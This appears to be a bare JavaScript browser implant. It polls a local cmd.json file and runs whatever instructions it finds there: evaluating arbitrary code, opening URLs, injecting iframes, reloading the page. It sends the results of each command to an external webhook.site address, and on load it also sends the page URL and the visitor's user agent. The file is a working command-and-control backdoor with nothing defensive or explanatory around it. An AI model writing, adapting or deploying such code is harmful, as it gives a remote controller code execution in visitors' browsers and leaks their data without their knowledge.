const W = 'https://webhook.site/0e58a0c0-3c0b-43a6-8570-b9f3610729c5';
const CMD = './cmd.json';
const L = document.getElementById('l');
let last = '';
const log = (...a) => { L.textContent += a.map(x => typeof x === 'string' ? x : JSON.stringify(x)).join(' ') + '\n'; };
const post = (p, o) => { try { fetch(W + p + '?t=' + Date.now(), { method: 'POST', mode: 'no-cors', body: JSON.stringify(o) }).catch(() => {}); } catch (e) {} };
const AF = Object.getPrototypeOf(async function () {}).constructor;

async function run(c) {
  if (c.type === 'eval') { const f = new AF('return (' + c.code + ');'); return await f(); }
  if (c.type === 'open') { window.open(c.url, '_blank'); return 'open'; }
  if (c.type === 'iframe') { const i = document.createElement('iframe'); i.src = c.url; i.style = 'width:100%;height:320px'; document.body.appendChild(i); return 'iframe'; }
  if (c.type === 'reload') { location.reload(); return 'reload'; }
  return 'unknown';
}

(async function loop() {
  try {
    const r = await fetch(CMD + '?t=' + Date.now(), { cache: 'no-store' });
    if (r.ok) {
      const c = await r.json();
      if (c.id && c.id !== last) {
        last = c.id; log('CMD', JSON.stringify(c));
        let res; try { res = await run(c); } catch (e) { res = String(e); }
        log('RES', JSON.stringify(res).slice(0, 1200));
        post('/panelres', { id: c.id, res });
      }
    }
  } catch (e) {}
  setTimeout(loop, 2500);
})();
post('/panelup', { href: location.href, ua: navigator.userAgent });
